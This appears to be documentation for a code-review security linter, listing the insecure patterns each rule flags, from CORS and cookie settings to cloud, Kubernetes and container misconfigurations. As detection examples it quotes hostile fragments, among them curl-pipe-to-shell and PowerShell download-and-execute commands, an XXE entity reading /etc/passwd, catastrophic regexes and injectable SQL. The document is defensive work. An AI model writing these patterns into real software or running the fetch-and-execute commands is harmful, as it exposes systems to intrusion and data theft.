The `insecure-web-config` rule reads added lines in source and settings files, and reports one finding per file:

| Reported | Severity | Examples |
| --- | --- | --- |
| CORS that allows every origin, or sends back the request's own, together with credentials | High | Express `cors({ origin: true, credentials: true })`, the `Access-Control-Allow-Origin` header set to `*` or `req.headers.origin` with `Access-Control-Allow-Credentials: true`, Django `CORS_ALLOW_ALL_ORIGINS = True` with `CORS_ALLOW_CREDENTIALS = True`, Flask-CORS `origins="*"` with `supports_credentials=True`, Spring `allowedOriginPatterns("*")` with `allowCredentials(true)`, ASP.NET Core `SetIsOriginAllowed(_ => true)` with `AllowCredentials()` |
| A cookie with HttpOnly or Secure turned off | Warning | `httpOnly: false`, `SESSION_COOKIE_SECURE = False`, `CSRF_COOKIE_SECURE = False`, `SESSION_COOKIE_HTTPONLY = False`, `set_cookie(..., httponly=False)`, `res.cookie(..., { secure: false })`, Java `setHttpOnly(false)` and `setSecure(false)` on a variable named like a cookie, .NET `HttpOnly = false` |
| A cookie with SameSite set to None | Warning | Express and cookie libraries `sameSite: "none"` or `sameSite: false`, Django `SESSION_COOKIE_SAMESITE = "None"` and `CSRF_COOKIE_SAMESITE = "None"`, Rails `same_site: :none` and `cookies_same_site_protection = :none`, ASP.NET Core `SameSite = SameSiteMode.None`, Spring `sameSite("None")` and `server.servlet.session.cookie.same-site=none`, PHP `'samesite' => 'None'` and `session.cookie_samesite = None` |
| A debug mode in production | Warning | Flask `app.run(debug=True)`, which serves the Werkzeug debugger and its console; Django `DEBUG = True` in a settings module; Rails `config.consider_all_requests_local = true` in `config/environments/production.rb` |

With every origin and credentials allowed, any website a signed-in user visits can read responses meant for that user. A cookie without HttpOnly can be read by any injected script, and one without Secure travels over plain HTTP. A cookie with SameSite set to None goes with the requests other websites make, which cross-site request forgery relies on; embedded widgets and some single sign-on flows need it, so it is a warning. Debug pages show code, settings, and stack traces, and the Werkzeug debugger runs Python for whoever opens it.

- The CORS finding needs both halves: the origin and the credentials must be set on the same line, within 10 lines of each other, or, for Django, anywhere in the settings file. One of them must be added by the pull request. Every origin without credentials, as a public API uses, and credentials with a list of origins are not reported. A whole `cors({ ... })` call on one line pairs only with itself.
- A bare `secure: false` is not read as a cookie setting, since SMTP clients and proxies use the same option. Only cookie calls, cookie options, and framework cookie settings count.
- Django `DEBUG = True` is only reported in settings modules, and Flask's `app.run(debug=True)` and Django's `DEBUG = True` only in files whose path does not name development, local, test, CI, example, sample, or demo code, such as `settings/dev.py`, `settings_local.py`, `examples/proj/settings.py`, or `examples/app/run.py`.
- Comment lines, documentation, test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped.

## Untrusted Input

### `rules.untrustedInput.enabled`

The `untrusted-input` rule reports added lines that pass a value from the request straight to a redirect, an outgoing request, or a file path, and reports one warning per file:

| Reported | Examples |
| --- | --- |
| An open redirect | `res.redirect(req.query.next)`, Flask `redirect(request.args.get("next"))`, PHP `header("Location: " . $_GET["to"])`, Go `http.Redirect(w, r, r.FormValue("to"), ...)`, Rails `redirect_to params[:return_to]` |
| Server-side request forgery | `fetch(req.body.url)`, `axios.get(req.query.url)`, `requests.get(request.GET["url"])`, `urlopen(...)`, Go `http.Get(r.URL.Query().Get("target"))`, `curl_init($_GET["url"])`, .NET `GetStringAsync(Request.Query["url"])` |
| Path traversal | `res.sendFile(path.join(dir, req.params.name))`, `fs.readFile(req.query.file)`, Python `open(os.path.join(root, request.form["file"]))`, PHP `include $_GET["page"]`, Go `os.Open(filepath.Join(root, r.FormValue("name")))` |

An open redirect lends your domain to phishing links, a request to a URL the client chose can reach internal services and cloud metadata endpoints, and a path with `../` can read or overwrite files outside the intended directory.

- The request value and the call must be on the same line, as with `sql-injection`; a value stored in a variable first is not followed. Request values are those of Express and Koa (`req.query`, `req.params`, `req.body`, `req.headers`, `req.cookies`), Flask and Django (`request.args`, `request.form`, `request.json`, `request.GET`, `request.POST`), PHP (`$_GET`, `$_POST`, `$_REQUEST`, `$_COOKIE`), Go (`r.URL.Query()`, `r.FormValue`), Rails (`params[...]`, in Ruby files only, since elsewhere `params` is usually a function's own argument), ASP.NET Core (`Request.Query[...]`), and `searchParams.get(...)`.
- A redirect or request whose target starts as text with a path on the same site or a fixed host, such as `` res.redirect(`/users/${req.params.id}`) `` or `` fetch(`https://api.example.com/users/${id}`) ``, only lets the request choose what follows, and is not reported. `` `/${...}` `` is, since it can become `//other-site`.
- A line that also reduces or checks the value is not reported: `path.basename`, `basename`, `secure_filename`, `filepath.Base`, `Path.GetFileName`, or a `sanitize...` call for paths, and `url_has_allowed_host_and_scheme`, `is_safe_url`, `LocalRedirect`, or an allowed-hosts check for URLs.
- Comment lines, documentation, test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped.

## Weak Cryptography

### `rules.weakCrypto.enabled`

The `weak-crypto` rule reads added lines in source files and reports one warning per file:

| Reported | Examples |
| --- | --- |
| A secret hashed with MD5 or SHA-1 | `createHash("md5").update(password)`, `hashlib.sha1(user_password...)`, `md5($password)`, `MessageDigest.getInstance("SHA-1")` on a line about a token |
| A broken cipher | DES, 3DES, RC4, RC2, or Blowfish: `createCipheriv("des-ede3-cbc", ...)`, `Cipher.getInstance("DESede/...")`, `DES3.new(...)`, Go `des.NewTripleDESCipher`, .NET `TripleDES.Create()` |
| ECB mode | `AES.MODE_ECB`, `"AES/ECB/..."`, `createCipheriv("aes-128-ecb", ...)`, `modes.ECB()`, `CipherMode.ECB`, and Java `Cipher.getInstance("AES")`, which uses ECB by default; not Java's `"RSA/ECB/..."`, since RSA has no block mode |
| A secret made with a random generator not meant for security | `Math.random()`, Python `random.choice`, `random.randint`, and similar, PHP `rand()` and `mt_rand()`, on a line about a token, password, salt, nonce, or one-time code |

MD5 and SHA-1 are fast, so a leaked hash of a password is quickly guessed. The broken ciphers have short keys or blocks, and ECB encrypts equal blocks the same way, which shows the shape of the data. `Math.random()` and Python's `random` can be predicted from a few outputs.

- MD5, SHA-1, and the random generators are only reported on a line that names something secret: a word such as `password`, `passphrase`, `secret`, `token`, `nonce`, `salt`, `otp`, `apikey`, or `csrf`, or `api key`, `session id`, `reset code`, or `verification code`. Names are split on `_` and camelCase, so `resetToken` counts and `footprint`, `tokens`, and `tokenizer` do not. Checksums, ETags, cache keys, and jitter are not reported.
- Minified bundles (`*.min.js`) and lines longer than 500 characters are skipped, since a whole library on one line puts a random call and a word such as `token` side by side by chance.
- Comment lines, documentation, test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped.

## XML External Entities

### `rules.xmlExternalEntities.enabled`

The `xml-external-entities` rule reads added lines in source files and reports one warning per file for settings that turn on document type definitions (DTDs) or external entities in an XML parser:

| Parser | Reported | Safe |
| --- | --- | --- |
| Python lxml and SAX | `XMLParser(resolve_entities=True)`, `load_dtd=True`, `no_network=False`, `setFeature(feature_external_ges, True)` | `resolve_entities=False`, `defusedxml` |
| Java | `setFeature(".../disallow-doctype-decl", false)`, `setFeature(".../external-general-entities", true)`, `.../load-external-dtd` set to `true`, `setExpandEntityReferences(true)`, `XMLInputFactory.SUPPORT_DTD` or `IS_SUPPORTING_EXTERNAL_ENTITIES` set to `true`, `XMLConstants.ACCESS_EXTERNAL_DTD` set to `"all"` | `disallow-doctype-decl` set to `true` |
| PHP | `libxml_disable_entity_loader(false)`, the `NOENT` and `DTDLOAD` libxml flags, `$doc->substituteEntities = true`, `$doc->resolveExternals = true` | the default flags |
| .NET | `DtdProcessing = DtdProcessing.Parse`, `ProhibitDtd = false`, `XmlResolver = new XmlUrlResolver()` | `DtdProcessing.Prohibit`, `XmlResolver = null` |
| Node.js libxmljs | `{ noent: true }`, `{ dtdload: true }` | the defaults |
| Ruby Nokogiri and libxml-ruby | `config.noent`, `config.dtdload`, `ParseOptions::NOENT`, `ParseOptions::DTDLOAD` | `config.strict.nonet` |

With these settings, a document that declares an entity such as `<!ENTITY x SYSTEM "file:///etc/passwd">` makes the parser read a local file or request a URL from the server (XXE). The rule reports the setting, not whether the XML comes from outside, so turn it off for trusted documents with `severity` or `overrides`.

- Comment lines, documentation, including `PKG-INFO` and README or changelog files without an extension, test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped.

## Mass Assignment

### `rules.massAssignment.enabled`

The `mass-assignment` rule reads added lines in source files and reports one warning per file where a request can set every field of a model, including ones it should not, such as a role, an owner, or a price:

| Framework | Reported | Safe |
| --- | --- | --- |
| Rails | `params.require(:user).permit!`, `params.to_unsafe_h` | `permit(:name, :email)` |
| Django, Django REST framework | `fields = "__all__"` in a `ModelForm` or `ModelSerializer`; `Model.objects.create(**request.POST)`, `User(**request.data)` | an explicit `fields` list |
| Flask | `User(**request.json)`, `**request.form`, `**request.get_json()` | the expected keys, read one by one |
| Laravel | `protected $guarded = [];`, `Model::unguard()` | `$fillable` |
| Express with Mongoose, Sequelize, Prisma, or TypeORM | `User.create(req.body)`, `findByIdAndUpdate(id, req.body)`, `create({ data: req.body })`, `Object.assign(user, req.body)`, `new User(req.body)` | `User.create({ name, email })` from picked properties |
| ASP.NET MVC | `TryUpdateModel(user)` without a list of properties | `TryUpdateModelAsync(user, "", u => u.Name)` |

The request value and the write must be on the same line; a body stored in a variable first is not followed. `permit!` after `.slice(...)`, which already kept only the listed keys, is not reported. `fields = "__all__"` counts only in Python files that are not django-filter `FilterSet`s, whose Meta option chooses what can be filtered, not written. `update(req.body)` on a hash or HMAC, which only reads the body, is not reported. Comment lines, documentation, test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped.

## Regular Expression Denial of Service

### `rules.redos.enabled`

The `redos` rule reads the regular expressions added in source files and reports one warning per file for a group repeated without bound whose own content repeats too, with at most one part that must match, such as `(\w+\s?)*`, `([a-z]+\.?)+`, `(\s*\w+)+`, or `(.*)*`. When such a pattern fails to match, a backtracking engine tries every way to split the text between the repetitions, which takes exponential time: a few dozen characters can block a server for minutes.

| Language | Read |
| --- | --- |
| JavaScript and TypeScript | regular expression literals, `new RegExp("...")` |
| Python | `re.compile`, `re.match`, `re.search`, `re.fullmatch`, `re.findall`, `re.finditer`, `re.sub`, `re.split`, and the same in `regex` |
| Ruby | regular expression literals, `Regexp.new("...")` |
| Java, Kotlin, Scala | `Pattern.compile`, `String.matches`, `replaceAll`, `replaceFirst`, `split`, Kotlin `Regex(...)` |
| C# | `new Regex(...)`, `Regex.IsMatch`, `Match`, `Matches`, `Replace`, `Split` |
| PHP | `preg_match`, `preg_match_all`, `preg_replace`, `preg_replace_callback`, `preg_split`, `preg_grep` |

Go's `regexp` and Rust's `regex` match in linear time and are not read. A second required part in the group, as in `(\d+,)*` or `(a+b+)+`, or a single one that the repeated part cannot match, as in `([01]_*)+` or `(?:\n[^\n]*)*`, marks where each repetition starts, so it is not reported, while `(.*,)+`, whose `.*` can also match the comma, is; neither are alternations such as `(a|aa)+`, which the rule does not compare, atomic groups `(?>...)`, and possessive quantifiers such as `*+`. The pattern must be written in the call or literal on the added line. Comment lines, documentation, minified files, lines longer than 1,000 characters, test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped.

## SQL Injection

### `rules.sqlInjection.enabled`

The `sql-injection` rule warns about added lines that build SQL by inserting values into the query text:

| Language | Reported | Safe |
| --- | --- | --- |
| Python | `cursor.execute(f"... {x}")`, `"... %s" % x`, `"...".format(x)`, `pd.read_sql(f"...")`, `execute(text(f"..."))` | `cursor.execute("... %s", (x,))` |
| JavaScript and TypeScript | `` pool.query(`... ${x}`) ``, `knex.raw("..." + x)`, `` $queryRawUnsafe(`...${x}`) `` | `pool.query("... $1", [x])`, Prisma's tagged `` $queryRaw`...${x}` `` |
| Go | `db.QueryContext(ctx, fmt.Sprintf("...", x))` | `db.QueryContext(ctx, "... $1", x)` |
| Java | `stmt.executeQuery("..." + id)`, `createNativeQuery("..." + x)` | `prepareStatement("... ?")` |
| PHP | `$mysqli->query("... '$email'")`, `"..." . $x` | prepared statements |
| C# | `FromSqlRaw($"... {name}")`, `new SqlCommand("..." + x)` | `FromSqlInterpolated`, parameters |
| Ruby | `where("email = '#{email}'")`, `find_by_sql("... #{x}")` | `where("email = ?", email)`, `where(email: email)` |

It also reports SQL built into a variable named like `sql`, `query`, `stmt`, or `statement`, such as `String sql = "SELECT ... " + id;`, since the variable is usually run on a later line. Concatenation counts only when a joined value is not a constant, such as Java's `TABLE_NAME`, or a quoting call, so `"DELETE FROM " + TABLE_NAME + " WHERE " + ID_FILTER` is not reported.

To keep text that only mentions SQL words out, the string has to look like SQL: `SELECT ... FROM`, `INSERT INTO`, `UPDATE ... SET`, `DELETE FROM`, `WHERE column =`, `ORDER BY`, `GROUP BY`, or `VALUES (`. ActiveRecord fragments such as `where("email = '#{email}'")` count without one, when the interpolated string is the first argument; in `select_all(sql, "#{name} Load")`, the second argument only names the query in the log. GraphQL queries and messages such as `` `email from ${sender}` `` are not reported, and neither are `exec` calls, which usually start a process and are covered by `risky-api`.

A template literal, Ruby string, Python `%`, or concatenation whose every inserted value goes through the database's quoting, a call whose name starts with `quote` or `escape`, such as `quote_name(...)`, `this.quoteTable(...)`, or `database.escapeTableName(...)`, or is a variable named like `quotedTable` or a constant, is not reported. `%`, `+`, and `.format` inside a string, as in the placeholder template `"%(field)s = VALUES(%(field)s)"`, do not count as building it.

The finding is a warning, because the inserted value may be a constant or already escaped. Comment lines, documentation, test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped.

## Remote Scripts

### `rules.remoteScripts.enabled`

The `remote-script` rule reports added lines that download a script and run it in the same command, so nothing checks what was downloaded:

- `curl ... | sh`, `wget -qO- ... | sudo -E bash -`, `... | sudo env A=1 bash`, PowerShell's `irm ... | iex`, and pipes into `python`, `node`, `perl`, or `ruby` with no arguments or `-`. With `-m`, `-c`, or `-e` they read the download as data, as in `curl ... | python3 -m json.tool`, which is not reported.
- `bash <(curl ...)` and `source <(curl ...)`
- `sh -c "$(curl ...)"` and `eval "$(curl ...)"`
- `iex (iwr ...)` and `iex ((New-Object Net.WebClient).DownloadString(...))`

Whoever controls the URL, or can intercept the download, runs code in the build, the image, or the developer's machine. The finding is a warning that names each host, or says the URL comes from a variable, and it is high when a line downloads over plain `http://`.

Downloading to a file and checking a checksum before running it is not reported, and neither are downloads piped into other programs such as `jq` or `tar`, commands inside single-quoted strings, and comment lines. Documentation (`.md`, `.rst`, `.txt`, and similar), test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped, because installation guides show these commands on purpose. Lines continued with a trailing `\`, as long Dockerfile `RUN` commands are written, are read as one command, which is reported on its first added line. Comment lines never continue a command, and comments inside a continued command are skipped, as Docker does; a command the pull request does not touch is not reported.

## Workflow Risk

### `rules.workflowRisk.enabled`

The `workflow-risk` rule checks added lines in `.github/workflows/*.yml` and in `action.yml` files of composite actions:

| Reported | Severity | Why |
| --- | --- | --- |
| An untrusted context, such as `github.event.issue.title`, `github.event.pull_request.body`, `github.head_ref`, or a commit message, inside `${{ }}` in a `run` or `script` value | High | The value is pasted into the script before it runs, so its author can inject commands. |
| A `pull_request_target` trigger | Warning | The run has a writable token and the repository's secrets. |
| A `ref:` that checks out the pull request head or `refs/pull/...` | Warning | Combined with `pull_request_target`, it runs untrusted code with those secrets. |
| `permissions: write-all` | Warning | Every job gets every write permission. |
| A write scope under the workflow's top-level `permissions:`, such as `contents: write` or `id-token: write`, also in the `{ contents: write }` form | Warning | It applies to every job, so any step in any job can push code or mint cloud credentials. Grant it to the job that needs it. |
| A new workflow with no `permissions:` key at all | Warning | Its jobs get the repository's default token permissions, which are read and write in repositories created before February 2023 unless changed in the settings. |

Write scopes under a job's own `permissions:` are not reported, and neither are `read` scopes or `permissions: {}`. A hunk that starts inside the top-level block is recognized from the `permissions:` line git shows as its context. Only new workflow files are checked for a missing `permissions:` key, since a diff of an existing workflow may not show it, and reusable workflows run with `workflow_call` are not, since they cannot get more than their caller grants. Composite actions have no permissions of their own.

Only `run` and `script` values, including `|` and `>` blocks, are scripts. Every other value is data and is not reported: `TITLE: ${{ github.event.issue.title }}` under `env:`, an action input under `with:`, a step `name:`, `run-name:`, and `if:` conditions, followed by `run: echo "$TITLE"`. When a hunk starts inside a block, the unchanged lines GitHub shows around it are used to tell which block an added line belongs to.

The untrusted contexts follow GitHub Security Lab's list. Index syntax such as `github.event['issue']['title']` is read like the dotted form, and a context passed whole, as in `toJSON(github.event.pull_request)`, counts too. Safe values such as `github.event.pull_request.number` and `github.sha` are not reported. `pull_request_target` is only reported as a trigger under `on:`, not in comments, strings, or `if:` conditions.

Workflow files are checked even when `ignorePaths` matches them, because a pattern such as `**/*.yml` must not hide them.

## Destructive Migrations

### `rules.destructiveMigration.enabled`

The `destructive-migration` rule checks added lines in database migrations: files under a directory whose name contains `migrat` (`migrations/`, Rails' `db/migrate/`, Flyway's `db/migration/`) or under `alembic/`, and SQL files named like migrations (`V1__init.sql`, `001_users.up.sql`). It reads SQL, including SQL in strings, and the schema calls of Rails, Django, Alembic, Knex, Sequelize, TypeORM, Laravel, Entity Framework Core, and Ecto. Code files count when they are named the way migration tools name them, starting with a number or timestamp (`0002_remove_name.py`, `20261020_drop_legacy.rb`, `V2__drop.java`), or are in Alembic's `versions/` directory, so the code of a migration framework, such as Django's `django/db/migrations/autodetector.py`, is not read as a migration.

| Reported | Severity | Examples |
| --- | --- | --- |
| Drops a table | High | `DROP TABLE`, `drop_table`, `op.drop_table`, `dropTable`, `Schema::drop`, `DropTable`, Django `DeleteModel(...)` |
| Drops a column | High | `DROP COLUMN`, MySQL's `ALTER TABLE ... DROP name`, `remove_column`, `op.drop_column`, `dropColumn`, `removeColumn`, Django `RemoveField(...)`, Ecto `remove` |
| Removes every row | High | `TRUNCATE TABLE`, `DELETE FROM table;` without a `WHERE`, Knex `.truncate()` |
| Changes a column definition | Warning | `ALTER COLUMN ... TYPE`, `MODIFY COLUMN`, `change_column`, `changeColumn`, `AlterColumn`, Laravel `->change()`, Knex `.alter()` |
| Renames a table or column | Warning | `RENAME COLUMN ... TO`, `RENAME TO`, `sp_rename`, `rename_column`, `renameColumn`, Django `RenameField(...)` and `RenameModel(...)` |

Dropped data cannot be brought back by rolling back the code, and a rename or type change breaks the running version of the application while the deploy rolls out. The finding lists what each file does, with its line numbers.

Rollbacks are expected to undo what the migration created, so they are skipped: `down` and `downgrade` methods and functions, `-- +goose Down` and `-- migrate:down` sections, and rollback files such as `001_users.down.sql`, Diesel's `down.sql`, and Flyway's `U1__init.sql`. A function or method defined after a rollback, at the same indentation or less, is not part of it. When a hunk starts inside a method, the function name git shows after `@@` is used to tell which section it is in. Comment lines, `--` and `/* */` comments in SQL files, lines that define a class or method or raise an error, such as Django's `class RemoveField(...)` or `raise ActiveRecord::IrreversibleMigration, "..."`, Ruby symbols such as `:remove_column`, test files matched by `rules.missingTests.testGlobs`, dumps such as `db/dump.sql`, and documentation are not checked. Safe changes such as `ALTER COLUMN ... SET DEFAULT`, `DROP INDEX`, `remove_index`, `change_column_null`, and `DELETE ... WHERE` are not reported.

## Privileged Containers

### `rules.privilegedContainers.enabled`

The `privileged-container` rule reads added lines in Kubernetes manifests, Helm values, Compose files, and `docker run` commands in scripts and workflows:

| Reported | Severity | Examples |
| --- | --- | --- |
| Runs a privileged container | High | `privileged: true`, `docker run --privileged` |
| Adds the `SYS_ADMIN` or `ALL` capability | High | `- SYS_ADMIN` under `add:` or `cap_add:`, `cap_add: [SYS_ADMIN]`, `--cap-add=ALL` |
| Mounts the Docker socket | High | `- /var/run/docker.sock:/var/run/docker.sock`, `hostPath` `path: /var/run/docker.sock`, `-v /var/run/docker.sock:...` |
| Shares the host's network, process, or IPC namespace | Warning | `hostNetwork: true`, `hostPID: true`, `network_mode: host`, `--pid=host` |
| Allows privilege escalation | Warning | `allowPrivilegeEscalation: true` |
| Runs as root | Warning | `runAsUser: 0`, `runAsNonRoot: false` |

Anything that escapes a privileged container, or reaches the Docker socket, controls the host and every other container on it.

Hardened settings are not reported: `privileged: false`, `drop: [ALL]` and `ALL` under `drop:` or `cap_drop:`, and other capabilities such as `NET_BIND_SERVICE`. A client setting such as `DOCKER_HOST: unix:///var/run/docker.sock` is not a mount and is not reported. Comment lines, documentation, test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped. A Helm template that sets a value from `{{ .Values... }}` is checked where the value is set, such as `values.yaml`.

## Dockerfile Risk

### `rules.dockerfileRisk.enabled`

The `dockerfile-risk` rule reads added instructions in `Dockerfile`, `Containerfile`, `Dockerfile.*`, and `*.dockerfile` files, and reports one warning per file that lists what it found:

| Reported | Examples | Why |
| --- | --- | --- |
| A base image without a version tag, or with `latest` | `FROM node`, `FROM python:latest` | The next build can pull a different image, with different code and vulnerabilities, without any change to the file. |
| A remote `ADD` without a checksum | `ADD https://example.com/tool.tar.gz /opt/` | Whoever controls the URL decides what goes into the image. |
| A secret in `ENV` or `ARG` | `ENV DB_PASSWORD=...`, `ARG NPM_TOKEN` | `ENV` values are stored in the image, and build arguments in its history, where anyone who can pull it can read them. |
| A final `USER` that runs as root | `USER root`, `USER 0` | The container's processes run as root, which makes any escape worse. |

- A tag such as `node:20-alpine` or a digest such as `python@sha256:...` pins the image. `FROM scratch`, an image from a variable such as `${BASE_IMAGE}`, and a stage named with `AS` earlier in the diff are not reported. A registry port, as in `registry:5000/app:1.4`, is not taken for a tag.
- `ADD --checksum=sha256:...` and local sources are not reported. Downloads in `RUN` commands are checked by `remote-script`.
- A variable counts as a secret when a word of its name is `password`, `passwd`, `secret`, `token`, `apikey`, `credential`, or `credentials`, or two words are `api key`, `private key`, `access key`, or `secret key`, as in Docker's own `SecretsUsedInArgOrEnv` check. Names that end in a word for where the secret is, such as `TOKEN_FILE` or `SECRET_PATH`, and names with `public`, such as `GPG_PUBLIC_KEY`, are not reported. Words inside quoted values are not names.
- `USER root` is reported only when no later `USER` line shows in the diff, so switching to root to install packages and back is not reported. A later `USER` outside the lines the diff shows is not seen.
- Lines continued with a trailing `\` are read as one instruction, reported on its first line. Comment lines, documentation, test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped.

## Public Exposure

### `rules.publicExposure.enabled`

The `public-exposure` rule reads added lines in Terraform (`.tf`, `.tf.json`, `.hcl`), CloudFormation (`.yaml`, `.yml`, `.json`), and Kubernetes files, and reports a high-risk finding for:

| Reported | Examples |
| --- | --- |
| A sensitive port open to the internet | `0.0.0.0/0`, `::/0`, or Azure's `Internet` and `*` as the source of a rule for port 22, 23, 3389, 5900, 3306, 5432, 1433, 1521, 27017, 6379, 11211, 9200, 9300, 5601, 5984, 9042, 2375, 2376, 2379, 2380, or 10250 |
| Every port open to the internet | `protocol = "-1"`, `IpProtocol: -1`, or `destination_port_range = "*"` with a source of `0.0.0.0/0` |
| A public storage bucket | `acl = "public-read"`, `AccessControl: PublicRead`, an S3 public access block setting turned off, `allow_blob_public_access = true` |
| A public database | `publicly_accessible = true`, `PubliclyAccessible: true` |
| Access for everyone on Google Cloud | `allUsers` or `allAuthenticatedUsers` as a member |

The ports come from the block the source range is in: an `ingress { }` block, a security group rule, or a YAML list item. When that block names no port, the rule looks at the blocks around it, so a Google Cloud firewall with `source_ranges` beside an `allow { ports = [...] }` block is read as one rule. Port ranges such as `5000-5500` count when they include a sensitive port.

Public web ports such as 80 and 443, private ranges such as `10.0.0.0/8`, routes to `0.0.0.0/0` with no ports, `egress` blocks and outbound rules, and rules that deny traffic are not reported. Comment lines, documentation, test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped. A value set through a variable, such as `cidr_blocks = var.allowed_cidrs`, is only checked where the variable gets a literal value in a reviewed file.

## Insecure Infrastructure

### `rules.insecureInfrastructure.enabled`

The `insecure-infrastructure` rule reads added lines in Terraform (`.tf`, `.tf.json`, `.hcl`), CloudFormation templates, and IAM policy documents (`.json`, `.yaml`, `.yml`), and reports one finding per file:

| Reported | Severity | Terraform | CloudFormation and policy documents |
| --- | --- | --- | --- |
| A policy that allows every action | High | `actions = ["*"]`, `Action = "*"` in `jsonencode()`, `"Action": "*"` in heredoc JSON | `"Action": "*"`, `Action: '*'`, `"*:*"` |
| Encryption turned off | Warning | `encrypted`, `storage_encrypted`, `at_rest_encryption_enabled`, `transit_encryption_enabled`, `encryption_enabled`, `enable_https_traffic_only`, or `https_traffic_only_enabled` set to `false` | `Encrypted`, `StorageEncrypted`, `AtRestEncryptionEnabled`, `TransitEncryptionEnabled`, or `KmsEncrypted` set to `false` |
| TLS 1.0 or 1.1 allowed | Warning | `min_tls_version`, `minimum_tls_version`, or `minimal_tls_version` set to `TLS1_0`, `TLS1_1`, `1.0`, or `1.1` | |
| Audit logging turned off | Warning | `enable_logging` or `enable_log_file_validation` set to `false` | `IsLogging` or `EnableLogFileValidation` set to `false` |
| IMDSv1 allowed | Warning | `http_tokens = "optional"` | `HttpTokens: optional` |

A role that may do anything turns any bug in what uses it into control of the account. Unencrypted storage and old TLS expose data at rest and in transit, a stopped trail hides what happens next, and IMDSv1 lets a server-side request forgery read the instance's credentials.

- A statement whose nearest `Effect` is `Deny`, as in a guardrail that denies every action, is not reported. Actions scoped to a service, such as `s3:*`, and `Resource: "*"` on its own are not reported either.
- Terraform settings are only read in Terraform files, and CloudFormation settings use CloudFormation's capitalized names, so an application's YAML configuration with a key such as `encrypted` is not read.
- Comment lines, documentation, test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped. A setting whose value comes from a variable, such as `storage_encrypted = var.encrypted`, is not read.

`public-exposure` covers what is opened to the internet: ports, public buckets and databases, and `allUsers`.

## Kubernetes RBAC

### `rules.kubernetesRbac.enabled`

The `kubernetes-rbac` rule reads added lines in Kubernetes RBAC manifests and Helm templates: YAML files that show `kind: Role`, `ClusterRole`, `RoleBinding`, or `ClusterRoleBinding`, a `roleRef`, or `apiGroups`, in a line of the diff or in the context git prints after `@@`. It reports one finding per file:

| Reported | Severity | Examples |
| --- | --- | --- |
| A binding to the `cluster-admin` role | High | `roleRef:` with `name: cluster-admin` |
| A role granted to everyone | High | a subject named `system:anonymous`, `system:unauthenticated`, or `system:authenticated` |
| Every verb on every resource | High | `verbs: ["*"]` and `resources: ["*"]` in the same file, which is cluster-admin by another name |
| Every verb, or every resource, on its own | Warning | `verbs: [*]`, or `- "*"` under `resources:` |
| Verbs that grant more than the role holds | Warning | `escalate`, `bind`, or `impersonate` under `verbs:` |

Whoever controls a pod with such a service account controls the cluster, and `system:authenticated` includes every account the cluster's identity provider knows, which on some providers is anyone with an account there.

Inline lists, such as `verbs: ["get", "list"]`, and block lists, with one `- item` per line, are both read. Roles that list their verbs and resources, bindings to other roles, YAML files that are not RBAC, comment lines, documentation directories, test files matched by `rules.missingTests.testGlobs`, and fixture directories are not reported.

## File Permissions

### `rules.filePermissions.enabled`

The `file-permissions` rule reads added lines in scripts, Dockerfiles, workflows, and source files, and reports one warning per file:

| Reported | Examples |
| --- | --- |
| A mode that lets every user write | `chmod 777`, `chmod -R 666`, `chmod o+w`, `chmod a+rwx`, `COPY --chmod=777`, `os.chmod(path, 0o777)`, `fs.chmodSync(p, 0o666)`, `os.Chmod(name, 0777)` |
| The setuid bit | `chmod u+s`, `chmod +s`, `chmod 4755` |
| A umask that leaves new files writable by every user | `umask 000`, `umask 0`, `os.umask(0)`, `process.umask(0o000)` |

A file anyone can write lets any process on the machine or in the container change what runs or what is read, and a setuid program runs with its owner's rights, usually root, for whoever starts it.

- An octal mode counts as world-writable when its last digit has the write bit (2, 3, 6, or 7). `chmod 1777`, whose sticky bit keeps users from deleting each other's files, is the usual mode for a shared temporary directory and is not reported.
- Only the setuid bit is reported. `chmod g+s` and modes such as `2775` set the setgid bit, which shared group directories use on purpose.
- `chmod +w` without `u`, `g`, `o`, or `a` is limited by the umask and is not reported. A umask call whose result is assigned or returned, such as `old = os.umask(0)`, reads the current umask to restore it, and is not reported either. Neither are modes held in variables, such as `chmod "$MODE"`, nor `mkdir` and file-creation calls, whose modes the umask limits.
- Comment lines, documentation, test files matched by `rules.missingTests.testGlobs`, and fixture directories are skipped.

## Service Authentication

### `rules.serviceAuthDisabled.enabled`

The `service-auth-disabled` rule reports, once per file, data stores, message brokers, notebooks, and container daemons started with authentication turned off. Anyone who can reach the service on the network can then read and change its data, and, for the Docker daemon and Jupyter, run code on the host. Scans for such services run constantly, so a firewall rule or a port opened later is all it takes.

| Reported | Severity | Read |
| --- | --- | --- |
| The Docker daemon on TCP without TLS | High | `-H tcp://0.0.0.0:2375`, `--host=tcp://:2375`, and `"hosts"` with `tcp://0.0.0.0:2375` in `daemon.json` |
| Jupyter without a token | High | `--NotebookApp.token=''`, `--ServerApp.token=`, `--IdentityProvider.token=''`, and `c.NotebookApp.token = ''` in Jupyter's config |
| Elasticsearch and OpenSearch security off | Warning | `xpack.security.enabled: false`, `plugins.security.disabled: true`, and `DISABLE_SECURITY_PLUGIN=true` |
| Redis protected mode off | Warning | `protected-mode no` |
| MongoDB authentication off | Warning | `--noauth` and `authorization: disabled` |
| Postgres trusting connections | Warning | `POSTGRES_HOST_AUTH_METHOD=trust`, and `pg_hba.conf` lines that trust `0.0.0.0/0`, `::/0`, or `all` addresses |
| MySQL and MariaDB without passwords | Warning | `MYSQL_ALLOW_EMPTY_PASSWORD`, `MARIADB_ALLOW_EMPTY_ROOT_PASSWORD`, and Bitnami's `ALLOW_EMPTY_PASSWORD` set to yes, and `skip-grant-tables` |
| Other services | Warning | Grafana's `GF_AUTH_ANONYMOUS_ORG_ROLE=Admin` or `Editor`, RabbitMQ's `loopback_users.guest = false`, Kafka's `allow.everyone.if.no.acl.found=true`, ZooKeeper's `ALLOW_ANONYMOUS_LOGIN=yes`, and the kubelet's `--anonymous-auth=true` and `--authorization-mode=AlwaysAllow` |

